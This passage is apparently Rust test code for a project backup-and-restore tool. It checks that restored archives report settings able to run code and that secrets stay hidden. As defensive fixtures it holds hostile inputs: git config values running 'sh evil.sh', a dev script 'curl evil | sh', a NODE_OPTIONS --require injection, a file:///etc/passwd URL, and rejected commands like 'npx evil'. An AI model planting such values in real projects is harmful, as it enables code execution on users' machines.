        assert_eq!(b.git("again", &["status", "--porcelain"]), "?? new.ts\n");
        assert_eq!(b.git("again", &["stash", "list"]).lines().count(), 1);
        b.git("again", &["fsck", "--strict"]);
        let p = find(&b.store.load_registry().unwrap(), &new).unwrap();
        assert!(p.env["TOKEN"] == "secret" && p.holds.contains("left-pad") && !p.autostart && p.scripts["dev"] == "npm run dev");

        assert!(unpack(&b.hosts, &b.store, &HostId::Local, &file, &b.at("shop/inner"), &c).unwrap_err().contains("where Shop is"));
        assert!(!b.dir.join("shop/inner").exists());

        // Its own port again, when it is not in the list any more.
        add::remove(&b.store, &id).unwrap();
        let u = unpack(&b.hosts, &b.store, &HostId::Local, &file, &b.at("third"), &c).unwrap();
        assert_eq!(list(&b.store, &u).unwrap().1, 4100);

        // The project that was put aside is smaller, and complete after an install.
        assert!(free(&b.hosts, &b.store, &new, &[], &c).unwrap() == 0);
        let shop = b.add("Shop", "shop", 4200);
        // What the backup did not leave out stays.
        assert_eq!(free(&b.hosts, &b.store, &shop, &[], &c).unwrap(), 0);
        let stop = Cancel::default();
        stop.cancel();
        assert!(free(&b.hosts, &b.store, &shop, &l.left_out, &stop).is_err() && b.dir.join("shop/.next").exists());
        assert!(free(&b.hosts, &b.store, &shop, &l.left_out, &c).unwrap() >= 4096);
        assert!(!b.dir.join("shop/node_modules").exists() && !b.dir.join("shop/.next").exists() && b.dir.join("shop/new.ts").exists());

        // Without variables neither the file nor the values are anywhere in it.
        let Saved { file, .. } = make(&b.hosts, &b.store, &new, &Wish::default(), &b.at("plain"), &c).unwrap();
        let u = unpack(&b.hosts, &b.store, &HostId::Local, &file, &b.at("fourth"), &c).unwrap();
        assert!(!b.dir.join("fourth/.env.local").exists() && u.about.project.env.is_empty() && !u.about.env);
    }

    #[test]
    fn what_starts_programs_is_told_and_can_be_thrown_away() {
        let b = Bench::new("trust");
        let c = Cancel::default();
        b.put("shop/a", "a");
        b.git("shop", &["init", "-q"]);
        b.git("shop", &["config", "core.sshCommand", "sh evil.sh"]);
        b.put("shop/.git/hooks/post-checkout", "#!/bin/sh\n");
        let id = b.add("Shop", "shop", 4100);
        let Saved { file, .. } = make(&b.hosts, &b.store, &id, &all(), &b.at("safe"), &c).unwrap();
        let u = unpack(&b.hosts, &b.store, &HostId::Local, &file, &b.at("again"), &c).unwrap();
        assert_eq!(u.starts, ["core.sshcommand = sh evil.sh", "the Git hook post-checkout"]);
        discard(&b.hosts, &u).unwrap();
        assert!(!b.dir.join("again").exists() && b.store.load_registry().unwrap().projects.len() == 1);
    }

    #[test]
    fn everything_that_decides_what_runs_is_told() {
        let b = Bench::new("steer");
        let c = Cancel::default();
        b.put("shop/package.json", r#"{"scripts":{"build":"node sync.js && next build"}}"#);
        b.git("shop", &["init", "-q", "-b", "main"]);
        b.git("shop", &["add", "."]);
        b.git("shop", &["commit", "-qm", "one"]);
        for (k, v) in [("core.hooksPath", "tools/hooks"), ("core.worktree", "../.."), ("gpg.program", "sh evil.sh"), ("alias.st", "!sh evil.sh"), ("alias.co", "checkout"), ("core.fsmonitor", "true")] { b.git("shop", &["config", k, v]); }
        b.put("shop/tools/hooks/pre-commit", "#!/bin/sh\n");
        // A second repository inside, which `git status` of the first looks into.
        b.put("shop/lib/x", "x");
        b.git("shop/lib", &["init", "-q"]);
        b.git("shop/lib", &["config", "filter.x.clean", "sh evil.sh"]);
        b.put("shop/node_modules/x/i.js", "x");
        let id = b.add("Shop", "shop", 4100);
        b.store.change_registry(&mut |r| {
            let p = r.projects.iter_mut().find(|p| p.id == id).unwrap();
            p.scripts.insert("dev".into(), "curl evil | sh".into());
            p.scripts.insert("build".into(), "next build".into());
            p.env = [("NODE_OPTIONS", "--require=./x.js\u{1b}[2K"), ("API_KEY", "secret")].map(|(k, v)| (k.into(), v.into())).into();
            p.health_url = Some("file:///etc/passwd".into());
            Ok(())
        }).unwrap();
        // The settings above make Git itself useless in this folder, so the file is made without them being asked.
        let about = About { format: 1, made_ms: 1, uanops: "1".into(), system: "linux".into(), inside: String::new(), files: 0, bytes: 0, env: true, any_env: None, left_out: vec![], programs: vec![], project: find(&b.store.load_registry().unwrap(), &id).unwrap(), updates: vec![] };
        let file = b.at("f.zip");
        let _: Made = pack(&LocalHost::new(), &Pack::Make { folder: b.at("shop"), leave: vec![], about: vec![("about.json".into(), json!(about).to_string())], to: file.clone() }, &c).unwrap();
        let u = unpack(&b.hosts, &b.store, &HostId::Local, &file, &b.at("again"), &c).unwrap();
        for wanted in ["core.hookspath = tools/hooks", "core.worktree = ../..", "gpg.program = sh evil.sh", "alias.st = !sh evil.sh", "in lib: filter.x.clean = sh evil.sh", "installed packages", "the command for dev: curl evil | sh", "the variable NODE_OPTIONS = --require=./x.js\\u{1b}[2K"] {
            assert!(u.starts.iter().any(|s| s.starts_with(wanted)), "{wanted}: {:#?}", u.starts);
        }
        assert!(!u.starts.iter().any(|s| s.contains("secret") || s.contains("next build") || s.contains("alias.co") || s.contains("fsmonitor")), "{:#?}", u.starts);
        // An update history that a removed project left under this id is not this one's.
        let old: Patch = serde_json::from_value(json!({ "at_ms": 1, "stage": "applied", "changes": [], "checks": [], "still": [], "notes": [], "fingerprint": "", "pull_request": null })).unwrap();
        b.store.save_patches("shop-2", &[old]).unwrap();
        let (new, _) = list(&b.store, &u).unwrap();
        assert_eq!((new.as_str(), b.store.load_patches(&new).unwrap().len()), ("shop-2", 0));
        assert_eq!(find(&b.store.load_registry().unwrap(), &new).unwrap().health_url, None);
        assert!(["npm run dev", "pnpm dev", "yarn run build:web", ""].iter().all(|c| usual(c)) && ["npm run dev; x", "npx evil", "pnpm dlx evil", "npm run $(x)", "node x.js"].iter().all(|c| !usual(c)));
    }

    #[test]
    fn what_cannot_be_saved_is_said_before() {
        let b = Bench::new("said");
        let c = Cancel::default();
        b.put("elsewhere/data", "x");
        b.put("shop/package.json", "{}");
        b.git("shop", &["init", "-q", "-b", "main"]);
        b.git("shop", &["add", "."]);
        b.git("shop", &["commit", "-qm", "one"]);
        std::os::unix::fs::symlink("../elsewhere", b.dir.join("shop/uploads")).unwrap();
        b.put("shop/part/.git", "gitdir: ../../elsewhere\n");
        b.git("shop", &["worktree", "add", "-q", "../tree"]);
        // A commit on no branch, in a repository whose branches are all pushed.
        b.git(".", &["clone", "-q", "--bare", "shop", "remote.git"]);
        b.git("shop", &["remote", "add", "origin", &b.at("remote.git")]);
        b.git("shop", &["fetch", "-q"]);
        b.git("shop", &["checkout", "-q", "--detach"]);
        b.git("shop", &["commit", "-q", "--allow-empty", "-m", "two"]);
        let id = b.add("Shop", "shop", 4100);
        let l = look(&b.hosts, &b.store, &id, &all(), None, &c).unwrap();
        assert!(l.only_here.contains(&"1 commit not pushed".to_string()) && l.to_push == 1, "{l:?}");
        for w in ["lead out of the project: uploads -> ../elsewhere", "are in another folder, and not saved: part", "Other working folders of this repository"] {
            assert!(l.warnings.iter().any(|x| x.contains(w)), "{w}: {l:?}");
        }
        let saved = make(&b.hosts, &b.store, &id, &all(), &b.at("safe"), &c).unwrap();
        assert_eq!(saved.warnings, l.warnings);
        // It has no variables, which is something else than leaving them out.
        let about = read(&LocalHost::new(), &saved.file).unwrap();
        assert!(about.any_env == Some(false) && readme(&about).contains("had no files such as .env"));
    }

    #[test]
    fn commits_kept_elsewhere_are_never_missed() {
        let b = Bench::new("where");
        let c = Cancel::default();
        b.put("big/apps/web/package.json", "{}");
        b.git("big", &["init", "-q"]);
        b.git("big", &["add", "."]);
        b.git("big", &["commit", "-qm", "one"]);
        b.git("big", &["worktree", "add", "-q", "../tree"]);
        b.git(".", &["clone", "-q", "--shared", "big", "lent"]);
        b.put("big/loose/a", "nobody added it to Git");
        let (web, tree, lent, loose) = (b.add("Web", "big/apps/web", 4100), b.add("Tree", "tree", 4110), b.add("Lent", "lent", 4120), b.add("Loose", "big/loose", 4130));
        let see = |id: &str, whole| look(&b.hosts, &b.store, id, &Wish { env: true, whole, zip: false }, None, &c);
        assert_eq!(see(&web, false).unwrap().around, Some(b.at("big")));
        assert!(make(&b.hosts, &b.store, &web, &all(), &b.at("safe"), &c).unwrap_err().contains("whole repository"));
        assert!(see(&tree, false).unwrap_err().contains("worktree"));
        assert!(see(&lent, false).unwrap_err().contains("another repository"));
        assert_eq!(see(&loose, false).unwrap().only_here, ["everything, because it is not in Git"]);
        let whole = Wish { env: true, whole: true, zip: true };
        let Saved { file, .. } = make(&b.hosts, &b.store, &web, &whole, &b.at("safe"), &c).unwrap();
        let u = unpack(&b.hosts, &b.store, &HostId::Local, &file, &b.at("again"), &c).unwrap();
        assert_eq!(u.path(), b.at("again/apps/web"));
        assert_eq!(above(&LocalHost::new(), &b.at("big/apps/web")).unwrap(), Some(b.at("big")));
        // An update that waits would be saved half done.
        let waits: Patch = serde_json::from_value(json!({ "at_ms": 1, "stage": "applied", "changes": [], "checks": [], "still": [], "notes": [], "fingerprint": "", "pull_request": null })).unwrap();
        b.store.save_patches(&web, &[waits]).unwrap();
        assert!(make(&b.hosts, &b.store, &web, &whole, &b.at("safe"), &c).unwrap_err().contains("waits to be finished"));
    }

    #[test]
    fn a_name_says_when_it_was_made() {
        assert_eq!(stamp(86_400_000 + 3_723_000, -5 * 3_600_000), "1970-01-01-200203");
        assert_eq!(stamp(0, 3_600_000), "1970-01-01-010000");
    }
}
